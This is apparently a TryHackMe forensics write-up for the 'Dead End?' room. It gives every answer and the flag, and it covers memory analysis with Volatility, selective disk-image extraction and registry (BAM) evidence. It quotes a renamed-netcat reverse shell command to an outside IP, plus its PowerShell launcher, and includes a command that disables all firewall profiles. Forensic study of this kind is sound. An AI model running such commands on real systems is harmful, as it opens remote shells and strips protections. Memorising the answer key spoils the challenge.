# Dead End? — TryHackMe

**Room:** Dead End? (`deadend`) — Memory & Disk Forensics
**Target:** `<MACHINE_IP>` (Task 2 analyst VM; disk image `D:\Disk\Robert.dd`, creds `Administrator` / `[REDACTED]`)

---

## Answers

### Task 1 — Memory

| Question | Answer |
|----------|--------|
| Suspicious binary (full path) | `C:\Tools\svchost.exe` |
| Referenced .txt file (full path) | `C:\Users\Bobby\Documents\tmp\part2.txt` |

### Task 2 — Disk

| Question | Answer |
|----------|--------|
| Suspicious binary (full path) | `C:\Tools\windows-networking-tools-master\windows-networking-tools-master\LatestBuilds\x64\Autoconnector.exe` |
| Registry path confirming the binary | `HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Services\bam\State\UserSettings\S-1-5-21-1966530601-3185510712-10604624-1008` (value name: `\Device\HarddiskVolume1\Tools\windows-networking-tools-master\windows-networking-tools-master\LatestBuilds\x64\Autoconnector.exe`) |
| Content of "Part2" | `faDB3XzJfcDF2T1R9` |
| Flag | `THM{6l4D_y0u_kNOw_h0w_2_p1vOT}` |

---

## Scenario

An endpoint ("Robert"/"Bobby") was compromised. We get two artefacts: a RAM dump (`memdump.mem`) and a 20 GiB NTFS disk image (`Robert.dd`). The task chain: find the suspicious binary in memory → find the text file its parent process references → confirm the binary on disk → find the registry path that proves it existed → recover "Part2" from the disk → assemble the flag.

---

## Task 1 — Memory (Volatility 3)

Artifact: `RobertMemdump.tar.gz` → `memdump.mem` (Windows 10 / Server 2019 build 17763, x64).

```bash
tar xzf RobertMemdump.tar.gz
pip install --break-system-packages volatility3   # binary: ~/.local/bin/vol

vol -f memdump.mem windows.info
vol -f memdump.mem windows.pslist
vol -f memdump.mem windows.cmdline
vol -f memdump.mem windows.dlllist --pid <PID>
```

Process tree showed the tell: a `powershell.exe` (PID 1036) spawning
`C:\Tools\svchost.exe` (PID 5228) — a system binary name running from a
non-standard path, with parent `powershell.exe` instead of `services.exe`:

```
"C:\Tools\svchost.exe" -e cmd.exe 10.14.74.53 6996
```

That's renamed netcat (`-e cmd.exe` = execute `cmd.exe`), a reverse shell to
`10.14.74.53:6996`. The same parent also spawned `notepad.exe` (PID 3580)
opening:

```
C:\Users\Bobby\Documents\tmp\part2.txt
```

Memory string checks confirmed the same indicators (`faDB3XzJfcDF2T1R9`
present verbatim in RAM; case-insensitive `thm{` hits were only Go
`algorithm{...}` false positives — the flag is **not** in RAM).

---

## Task 2 — Disk (in-place on the analyst VM)

The disk image lives on the Task 2 lab machine at `D:\Disk\Robert.dd`
(20 GiB, single NTFS volume, MD5 `29ec8a6cb965a1dc0068eada0a34cc04`).
**Analyze in place — do not transfer the whole image.** The analyst VM is
RAM-starved (~2 GB, ~650 MB free): a full-image PowerShell byte-scan exhausts
the commit limit and wedges WinRM (`CO_E_SERVER_EXEC_FAILURE 0x80080005` /
"paging file is too small"). Use low-memory native tooling only:
7-Zip listing + selective small-file extraction + `findstr` on extracted files.

WinRM on a fresh instance may start filtered (public firewall profile).
If RDP is up but 5985 is filtered, connect via RDP
(`xfreerdp /v:<MACHINE_IP> /u:Administrator /cert:ignore`), open an elevated
cmd, and run:

```powershell
netsh advfirewall set allprofiles state off
```

### 1. List the image with 7-Zip (native, low RAM)

The analyst box has no internet and no usable extractor, so push portable
7-Zip from Kali over the VPN HTTP server, then:

```powershell
cmd /c "C:\temp\7z.exe l D:\Disk\Robert.dd > C:\temp\dd_list.txt"   # 425,010 entries
```

Pull the listing back to Kali (`curl.exe -T` against a Kali HTTP receiver)
and grep locally. Key entries:

```
Tools\svchost.exe                                   (45,272 B)
Users\Bobby\Documents\tmp\part2.txt                 (21 B)
Users\Bobby\Documents\tmp\connector.ps1             (127 B)
Users\Bobby\AppData\...\Recent\{part2,connector,tmp,Tools}.lnk
```

No other candidate files: no `$Recycle.Bin`, no ADS, no archives, no
`part1` file, no Prefetch (SysMain disabled). Bobby's
`Documents\Documents\*` (Latin practice, resume notes) are pure
lorem-ipsum distractors.

Note the wording split between tasks: Task 1 asks for the *most apparently
suspicious* binary in RAM — `C:\Tools\svchost.exe`, the renamed netcat
reverse shell. Task 2 asks for the suspicious binary *in the disk image*,
and its answer-format placeholder
(`*:\*****\*******************************\*******************************\************\***\*************.***`)
only fits the long staged path
`C:\Tools\windows-networking-tools-master\windows-networking-tools-master\LatestBuilds\x64\Autoconnector.exe`
— the connector binary under `C:\Tools` that proves the staging chain.

### 2. Extract the small candidates

```powershell
$args1 = 'x', 'D:\Disk\Robert.dd', '-oD:\cand', '-y',
  'Users\Bobby\Documents\tmp\*',
  'Users\Bobby\Documents\Documents\Latin\*',
  'Users\Bobby\Documents\Documents\Adulting\ResumeNotes.txt',
  'Users\Bobby\AppData\Roaming\Microsoft\Windows\Recent\*.lnk'
& C:\temp\7z.exe $args1
```

Contents:

```
part2.txt       -> faDB3XzJfcDF2T1R9
connector.ps1   -> Start-Process -NoNewWindow "C:\Tools\svchost.exe" "-e cmd.exe 10.14.74.53 6996"
                   C:\Windows\system32\NOTEPAD.EXE $args[0]
ResumeNotes.txt -> benign resume-writing notes
Latin *.txt     -> lorem-ipsum filler
```

`connector.ps1` is the launcher: it starts the renamed netcat reverse
shell, then opens the passed text file (`part2.txt`) in Notepad — exactly
the parent/child story from the memory dump.

### 3. Registry — confirming the binary (BAM)

Extract the hives (note Amcache lives under `Windows\appcompat\Programs\`,
not `config\`):

```powershell
$hiveArgs = 'x', 'D:\Disk\Robert.dd', '-oD:\hives2', '-y',
  'Windows\System32\config\SOFTWARE',
  'Windows\System32\config\SYSTEM',
  'Windows\appcompat\Programs\Amcache.hve',
  'Users\Bobby\NTUSER.DAT'
& C:\temp\7z.exe $hiveArgs
```

7-Zip-extracted hives usually fail `reg load` ("Database corrupt"), so pull
them to Kali and parse with `python-registry`. Findings:

- **Run keys clean**; no `Tools\svchost` string in NTUSER/SYSTEM/SOFTWARE/
  Amcache/UsrClass or their `.LOG` transaction files.
- Amcache/UserAssist/MuiCache record the staged connector binary:
  `C:\Tools\windows-networking-tools-master\windows-networking-tools-master\LatestBuilds\x64\Autoconnector.exe`
  — but not `C:\Tools\svchost.exe` itself (it was launched by script, not double-clicked).
- **SYSTEM hive → BAM** (`HKLM\SYSTEM\ControlSet001\Services\bam\State\UserSettings\S-1-5-21-1966530601-3185510712-10604624-1008\...`):
  the Background Activity Moderator key holds an execution timestamp entry
  whose **value name** is the full device path of the executed binary:

  ```
  \Device\HarddiskVolume1\Tools\windows-networking-tools-master\windows-networking-tools-master\LatestBuilds\x64\Autoconnector.exe
  ```

  SID `S-1-5-21-1966530601-3185510712-10604624-1008` = Bobby (confirmed via
  `SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList` →
  `C:\Users\Bobby`). This is the registry confirmation of the
  `C:\Tools\...` binary execution chain.

(For completeness, the Shimcache/`AppCompatCache` blob in SYSTEM also lists
execution paths such as `C:\Users\Bobby\Downloads\svchost.exe` and
`C:\Users\Administrator\Downloads\Tools\Tools\svchost.exe` — the binary was
staged through Downloads before landing in `C:\Tools`.)

### 4. Registry — the flag fragment

A targeted key/value walk of SOFTWARE for `THM{`/`VEhNe`/`part1` finds one
planted value:

```
HKEY_LOCAL_MACHINE\SOFTWARE\Classes\svcnotes\fl.ag  (default) = VEhNezZsNERfeTB1X2tOT3d
```

That's base64 without padding: `VEhNe{6l4D_y0u_kNOw`. It's only the first
half — the rest is "Part2".

### 5. Assemble the flag

```bash
printf '%s' 'VEhNezZsNERfeTB1X2tOT3d' 'faDB3XzJfcDF2T1R9' | base64 -d
# THM{6l4D_y0u_kNOw_h0w_2_p1vOT}
```

```
registry fragment : VEhNezZsNERfeTB1X2tOT3d
part2.txt content : faDB3XzJfcDF2T1R9
concatenated b64  : VEhNezZsNERfeTB1X2tOT3dfaDB3XzJfcDF2T1R9   (40 chars, no padding needed)
decoded           : THM{6l4D_y0u_kNOw_h0w_2_p1vOT}
```

---

## Lessons

- **Analyze the disk image in place.** The analyst VM has the right tools
  (FTK Imager etc.) and is RAM-starved: 7-Zip listing + selective extraction
  is safe; a full-image PowerShell scan wedges the box (commit limit).
- System-named binaries outside `System32` (e.g. `C:\Tools\svchost.exe`)
  with a script parent process are the classic memory-forensics tell.
- Script-launched binaries often miss UserAssist/Amcache — check **BAM**
  (`Services\bam\State\UserSettings\<SID>`) in the SYSTEM hive for
  execution timestamps keyed by full device path.
- Flags can be split: base64 fragment in an obscure registry key
  (`Classes\svcnotes\fl.ag`) + a text-file fragment (`part2.txt`).
  `VEhNe` is the base64 prefix of `THM{` — grep hives/memory for it.
- `reg load` rejects 7-Zip-extracted (dirty) hives; pull hives to Kali and
  parse offline with `python-registry`. `.LOG` files are transaction logs,
  not standalone hives.
